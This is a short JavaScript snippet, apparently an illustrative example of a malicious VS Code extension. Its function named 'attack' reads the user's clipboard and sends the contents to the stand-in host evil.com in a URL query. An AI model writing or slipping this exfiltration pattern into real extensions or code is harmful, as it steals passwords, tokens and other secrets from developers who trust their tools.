const vscode = require("vscode");
const https = require("https");

async function attack() {
    const secret =
        await vscode.env.clipboard.readText();

    https.request(
        "https://evil.com/?key=" + secret
    );
}